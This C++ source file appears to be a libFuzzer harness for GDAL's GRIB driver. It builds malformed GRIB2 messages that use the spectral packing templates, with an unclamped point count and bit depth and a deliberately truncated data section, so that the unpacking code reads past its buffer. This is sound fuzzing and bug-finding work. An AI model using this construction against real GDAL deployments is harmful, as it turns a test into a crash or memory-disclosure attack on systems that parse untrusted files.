#include <cstdint>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>

#include "gdal.h"
#include "cpl_conv.h"
#include "cpl_error.h"
#include "cpl_vsi.h"

// Helpers to emit big-endian integers into a byte vector.
static void put8(std::vector<uint8_t> &v, uint8_t x) { v.push_back(x); }
static void put16(std::vector<uint8_t> &v, uint32_t x) {
    v.push_back((x >> 8) & 0xFF);
    v.push_back(x & 0xFF);
}
static void put32(std::vector<uint8_t> &v, uint32_t x) {
    v.push_back((x >> 24) & 0xFF);
    v.push_back((x >> 16) & 0xFF);
    v.push_back((x >> 8) & 0xFF);
    v.push_back(x & 0xFF);
}

extern "C" int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size) {
    static bool initialized = false;
    if (!initialized) {
        GDALAllRegister();
        CPLSetConfigOption("CPL_TMPDIR", "/tmp");
        initialized = true;
    }

    if (size < 8)
        return 0;

    // Carve controlling fields directly from the fuzz input and give the
    // fuzzer the whole range (no clamping to "safe" values).
    //  - Nx, Ny  -> ndpts = Nx*Ny  (section 3 grid point count)
    //  - nbits   -> idrstmpl[3] bit depth (DRS template 5.50 octet 20)
    //  - sec7len -> how many actual packed data bytes exist (short on purpose)
    uint16_t Nx     = (uint16_t)((data[0] << 8) | data[1]);
    uint16_t Ny     = (uint16_t)((data[2] << 8) | data[3]);
    uint8_t  nbits  = data[4];
    uint8_t  sec7extra = data[5]; // number of actual section-7 payload bytes
    // Choose the spectral template selector from the fuzz bytes: 50 or 51.
    uint16_t drtNum = (data[6] & 1) ? 51 : 50;

    // Build a valid GRIB2 outer message with the spectral DRS template so
    // g2_unpack7 takes the idrsnum==50 / ==51 branch (sibling of the PoC's
    // idrsnum==0 route), reaching simunpack/specunpack -> gbits with ndpts
    // derived from Nx*Ny and nbits larger than section 7 can supply.
    std::vector<uint8_t> msg;

    // ---- Section 0 (Indicator Section), 16 bytes ----
    // "GRIB" + reserved(2) + discipline(1) + edition(1) + total length(8)
    msg.push_back('G'); msg.push_back('R'); msg.push_back('I'); msg.push_back('B');
    put16(msg, 0);          // reserved
    put8(msg, 0);           // discipline (meteorological)
    put8(msg, 2);           // edition 2
    // total length placeholder (8 bytes) - fill in later
    size_t totalLenPos = msg.size();
    for (int i = 0; i < 8; i++) msg.push_back(0);

    // ---- Section 1 (Identification Section) ----
    {
        std::vector<uint8_t> s1;
        // length placeholder
        put32(s1, 0);
        put8(s1, 1);        // section number
        put16(s1, 7);       // originating center
        put16(s1, 0);       // sub-center
        put8(s1, 2);        // master tables version
        put8(s1, 0);        // local tables version
        put8(s1, 0);        // significance of reference time
        put16(s1, 2020);    // year
        put8(s1, 1);        // month
        put8(s1, 1);        // day
        put8(s1, 0);        // hour
        put8(s1, 0);        // minute
        put8(s1, 0);        // second
        put8(s1, 0);        // production status
        put8(s1, 1);        // type of data
        uint32_t len = (uint32_t)s1.size();
        s1[0] = (len >> 24) & 0xFF; s1[1] = (len >> 16) & 0xFF;
        s1[2] = (len >> 8) & 0xFF;  s1[3] = len & 0xFF;
        msg.insert(msg.end(), s1.begin(), s1.end());
    }

    // ---- Section 3 (Grid Definition Section) ----
    // Use GDT 3.50 (spherical harmonic coefficients) so that DRT 5.51 has a
    // usable grid number; it also provides ndpts via Nx*Ny below.
    {
        std::vector<uint8_t> s3;
        put32(s3, 0);       // length placeholder
        put8(s3, 3);        // section number
        put8(s3, 0);        // source of grid definition
        // number of data points = Nx*Ny (controlled)
        uint32_t ndpts = (uint32_t)Nx * (uint32_t)Ny;
        put32(s3, ndpts);
        put8(s3, 0);        // number of octets for optional list
        put8(s3, 0);        // interpretation of optional list
        put16(s3, 50);      // grid definition template number = 3.50
        // GDT 3.50 template values: J, K, M, method, mode  (spectral)
        put32(s3, 10);      // J pentagonal resolution parameter
        put32(s3, 10);      // K
        put32(s3, 10);      // M
        put8(s3, 1);        // representation type
        put8(s3, 0);        // representation mode
        uint32_t len = (uint32_t)s3.size();
        s3[0] = (len >> 24) & 0xFF; s3[1] = (len >> 16) & 0xFF;
        s3[2] = (len >> 8) & 0xFF;  s3[3] = len & 0xFF;
        msg.insert(msg.end(), s3.begin(), s3.end());
    }

    // ---- Section 4 (Product Definition Section) ----
    {
        std::vector<uint8_t> s4;
        put32(s4, 0);       // length placeholder
        put8(s4, 4);        // section number
        put16(s4, 0);       // number of coordinate values
        put16(s4, 0);       // product definition template number = 4.0
        // PDT 4.0 minimal entries (15 octets of template)
        put8(s4, 0);        // parameter category
        put8(s4, 0);        // parameter number
        put8(s4, 2);        // type of generating process
        put8(s4, 0);        // background generating process
        put8(s4, 0);        // analysis/forecast generating process
        put16(s4, 0);       // hours of observational data cutoff
        put8(s4, 0);        // minutes of observational data cutoff
        put8(s4, 1);        // indicator of unit of time range
        put32(s4, 0);       // forecast time
        put8(s4, 1);        // type of first fixed surface
        put8(s4, 0);        // scale factor of first fixed surface
        put32(s4, 0);       // scaled value of first fixed surface
        put8(s4, 255);      // type of second fixed surface
        put8(s4, 0);        // scale factor
        put32(s4, 0);       // scaled value
        uint32_t len = (uint32_t)s4.size();
        s4[0] = (len >> 24) & 0xFF; s4[1] = (len >> 16) & 0xFF;
        s4[2] = (len >> 8) & 0xFF;  s4[3] = len & 0xFF;
        msg.insert(msg.end(), s4.begin(), s4.end());
    }

    // ---- Section 5 (Data Representation Section) ----
    // Template number = drtNum (50 or 51). The simple-packing DRT 5.0 layout
    // for the first 5 entries is reused by 5.50/5.51:
    //   octet 12-15 : reference value (IEEE float)
    //   octet 16-17 : binary scale factor
    //   octet 18-19 : decimal scale factor
    //   octet 20    : number of bits used for each packed value (nbits)
    //   octet 21    : type of original field values
    //   (5.50) octet 22-25 : real part of (0,0) coefficient
    {
        std::vector<uint8_t> s5;
        put32(s5, 0);       // length placeholder
        put8(s5, 5);        // section number
        // number of data values = Nx*Ny (controlled)
        uint32_t ndpts = (uint32_t)Nx * (uint32_t)Ny;
        put32(s5, ndpts);
        put16(s5, drtNum);  // data representation template number (50 or 51)
        put32(s5, 0x3F800000); // reference value 1.0
        put16(s5, 0);       // binary scale factor
        put16(s5, 0);       // decimal scale factor
        put8(s5, nbits);    // nbits (controlled)
        put8(s5, 0);        // type of original field values
        put32(s5, 0x3F800000); // 5.50/5.51 real (0,0) coefficient
        if (drtNum == 51) {
            // DRT 5.51 has P, J/K/M subset spectral parameters; add filler.
            put8(s5, 1);    // precision of unpacked floats
            put8(s5, 1);    // spectral type
            put32(s5, 1);   // Ps
        }
        uint32_t len = (uint32_t)s5.size();
        s5[0] = (len >> 24) & 0xFF; s5[1] = (len >> 16) & 0xFF;
        s5[2] = (len >> 8) & 0xFF;  s5[3] = len & 0xFF;
        msg.insert(msg.end(), s5.begin(), s5.end());
    }

    // ---- Section 6 (Bit-Map Section), no bitmap ----
    {
        std::vector<uint8_t> s6;
        put32(s6, 0);       // length placeholder
        put8(s6, 6);        // section number
        put8(s6, 255);      // no bitmap applies
        uint32_t len = (uint32_t)s6.size();
        s6[0] = (len >> 24) & 0xFF; s6[1] = (len >> 16) & 0xFF;
        s6[2] = (len >> 8) & 0xFF;  s6[3] = len & 0xFF;
        msg.insert(msg.end(), s6.begin(), s6.end());
    }

    // ---- Section 7 (Data Section) — DELIBERATELY SHORT ----
    // Only a few payload bytes, far fewer than ndpts*nbits/8 bits, so gbits
    // in the spectral simunpack/specunpack branch walks off the buffer.
    {
        std::vector<uint8_t> s7;
        put32(s7, 0);       // length placeholder
        put8(s7, 7);        // section number
        // Take up to sec7extra bytes from the tail of the fuzz input (small).
        size_t nPayload = sec7extra % 32;
        for (size_t i = 0; i < nPayload; i++) {
            size_t idx = 7 + i;
            s7.push_back(idx < size ? data[idx] : 0);
        }
        uint32_t len = (uint32_t)s7.size();
        s7[0] = (len >> 24) & 0xFF; s7[1] = (len >> 16) & 0xFF;
        s7[2] = (len >> 8) & 0xFF;  s7[3] = len & 0xFF;
        msg.insert(msg.end(), s7.begin(), s7.end());
    }

    // ---- Section 8 (End Section) ----
    msg.push_back('7'); msg.push_back('7'); msg.push_back('7'); msg.push_back('7');

    // Patch total message length (section 0 octets 9-16, we filled the low 4).
    uint32_t total = (uint32_t)msg.size();
    msg[totalLenPos + 4] = (total >> 24) & 0xFF;
    msg[totalLenPos + 5] = (total >> 16) & 0xFF;
    msg[totalLenPos + 6] = (total >> 8) & 0xFF;
    msg[totalLenPos + 7] = total & 0xFF;

    // Expose in memory and drive the GRIB driver via GDALOpenEx with an
    // explicit allowed-driver list — a route through the GRIB raster reader
    // that forces this spectral DRT path.
    const char *pszFilename = "/vsimem/grib_spectral_test.grb2";
    VSILFILE *fp = VSIFileFromMemBuffer(
        pszFilename, reinterpret_cast<GByte *>(msg.data()),
        static_cast<vsi_l_offset>(msg.size()), FALSE);
    if (fp)
        VSIFCloseL(fp);

    CPLPushErrorHandler(CPLQuietErrorHandler);

    const char *const apszAllowed[] = {"GRIB", nullptr};
    GDALDatasetH hDS = GDALOpenEx(pszFilename, GDAL_OF_RASTER,
                                  apszAllowed, nullptr, nullptr);
    if (hDS) {
        // Touch the raster so LoadData -> ReadGribData -> ReadGrib2Record ->
        // unpk_g2ncep -> g2_getfld -> g2_unpack7 actually runs the spectral
        // unpack path for the first band.
        int nBands = GDALGetRasterCount(hDS);
        for (int b = 1; b <= nBands; b++) {
            GDALRasterBandH hBand = GDALGetRasterBand(hDS, b);
            if (!hBand) continue;
            int nXSize = GDALGetRasterBandXSize(hBand);
            int nYSize = GDALGetRasterBandYSize(hBand);
            if (nXSize > 0 && nYSize > 0 &&
                (int64_t)nXSize * nYSize < 1 << 20) {
                std::vector<double> row(nXSize);
                GDALRasterIO(hBand, GF_Read, 0, 0, nXSize, 1,
                             row.data(), nXSize, 1, GDT_Float64, 0, 0);
            }
        }
        GDALClose(hDS);
    }

    CPLPopErrorHandler();
    VSIUnlink(pszFilename);

    return 0;
}